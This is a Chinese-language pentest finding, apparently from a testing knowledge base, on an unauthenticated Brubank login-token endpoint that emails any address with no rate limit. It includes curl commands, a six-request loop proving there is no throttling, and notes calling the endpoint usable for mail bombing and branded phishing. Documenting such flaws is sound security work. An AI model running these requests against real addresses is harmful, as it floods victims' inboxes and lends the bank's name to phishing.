# endpoint1 POST /login/request-token —— 匿名任意收件人邮件派发（无频控）

## 结论
`POST https://endpoint1.<domain>/login/request-token`（form-urlencoded，字段 `emailAddress`）
无需认证 / Cookie / 验证码 / CSRF。只要 `emailAddress` 非空，服务端即用官方模板
（from: `info@brubank.com`，显示名 Brubank）向该地址异步投递品牌邮件：
- 地址**不存在对应账号** → 主题 `Cuenta no encontrada`，正文
  「Alguien intentó ingresar a brubank usando la dirección de email ... pero esa dirección no corresponde a un usuario de brubank」
- 地址存在账号 → 推测为登录/自动登录类通知（本条**仅实测了不存在账号**的模板，勿对外臆断）

同一地址 52 秒内连发 6 次全部 200、收信 6 封、无 429 → **无频率限制**。

## 与同目标其它入口的差异（先看这里，别重复劳动）
| 入口 | 参数位置 | 模板 | 频控 | 结论 |
|---|---|---|---|---|
| `/startup`（条目 1050） | query `email` | 注册验证 confirm-email | 按收件人限流，第 4 次起 `429` `code52`，窗口 >11min（条目 1051 negative） | 可发信，不可轰炸 |
| `/login/request-token`（本条目） | form body `emailAddress` | `Cuenta no encontrada` 登录通知 | **实测无 429，6 次/52 秒全 200** | 可轰炸 |

即：真正可用的「任意收件人邮件轰炸」落在本条，`/startup` 那条的 negative 结论不要套用到此入口。

## 前置条件
1. 网关公网可达；无需任何凭据。
2. 一个可收信的自控邮箱（api.mail.tm 一类，用其 REST API 轮询取证）。
3. 本机有 fake-ip/企业代理时必须 `curl --noproxy '*'`（或 requests `trust_env=False`），
   否则代理页会造成假 200 / 假 400——本类任务第一大误报源。

## 复现步骤

### 1) 单发定性（字段必须是 emailAddress，必须放 form body）
```
POST /login/request-token HTTP/2
Host: endpoint1.<domain>
Content-Type: application/x-www-form-urlencoded
User-Agent: <浏览器 UA>

emailAddress=victim@example.com
```
```bash
curl -sk --noproxy '*' -D - -o /dev/null -X POST \
  "https://endpoint1.<domain>/login/request-token" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data-urlencode "emailAddress=victim@example.com"
```
判据：`HTTP/2 200` + `content-length: 0`（异步发信，空体是正常的，不代表失败）。

### 2) 收件箱取证（证明"真发出去了"，否则 200 不算数）
```bash
TOKEN=$(curl -s -X POST https://api.mail.tm/token -H 'Content-Type: application/json' \
  -d '{"address":"<自控邮箱>","password":"<密码>"}' | jq -r .token)
curl -s https://api.mail.tm/messages -H "Authorization: Bearer $TOKEN" | jq \
  '.hydra:member[] | {from:.from.address, subject, createdAt}'
```
命中：`from = info@brubank.com`、`subject = "Cuenta no encontrada"`（不存在账号时），
`createdAt` 与请求时间相差 <1~2 分钟。

### 3) 判无频控（本入口的核心价值）
```bash
for i in 1 2 3 4 5 6; do
  curl -sk --noproxy '*' -o /dev/null -w "%{http_code} %{size_download}\n" \
    -X POST "https://endpoint1.<domain>/login/request-token" \
    -H "Content-Type: application/x-www-form-urlencoded" \
    --data-urlencode "emailAddress=<同一自控邮箱>"
  sleep 2
done
```
实测回显：6/6 行 `200 0`，无 `429`；对应收件箱时间戳 01:15:45, 01:16:25, :28, :31, :34, :37。

### 4) 负对照（界定参数绑定与校验强度）
| 变体 | 结果 |
|---|---|
| `emailAddress=`（空）或字段缺失 | `HTTP/2 400`，0B |
| 改 JSON body 或 query 传参 | `HTTP/2 400`，0B（只吃 form-urlencoded body） |
| `emailAddress=abc`（非法邮箱格式） | **仍 200/0B 并真实发信** → 服务端不校验格式 |

## 影响面与上限
- 任意收件人（无需是该行客户）+ 官方真实发件人与真实模板 → 邮件轰炸、品牌化钓鱼的可信投递原语。
- 与 `/startup` 不同，这里没有可期的 429，可持续推送。
- **未**取得账号、会话、令牌或数据；HTTP 响应不区分邮箱是否存在（均 200/0B），
  不能用它做账号枚举（邮件差异只体现在受害者自己的收件箱里）。
- 授权测试只打自控邮箱，勿对真实客户地址轰炸。

## 常见失败原因
| 现象 | 原因 |
|---|---|
| 400 / 0B | `emailAddress` 空或缺失；或参数没放 form-urlencoded body（放 query/JSON 均 400） |
| 200 却收不到信 | 进垃圾箱；目标侧按收件域灰名单；异步延迟（mail.tm 可达数十秒） |
| 403 / 挑战页 | 前置 Azure Front Door / WAF 拦截（看 `x-azure-ref`），不是接口不存在 |
| 以为能做账号枚举 | 不能：HTTP 层对存在/不存在账号响应一致 |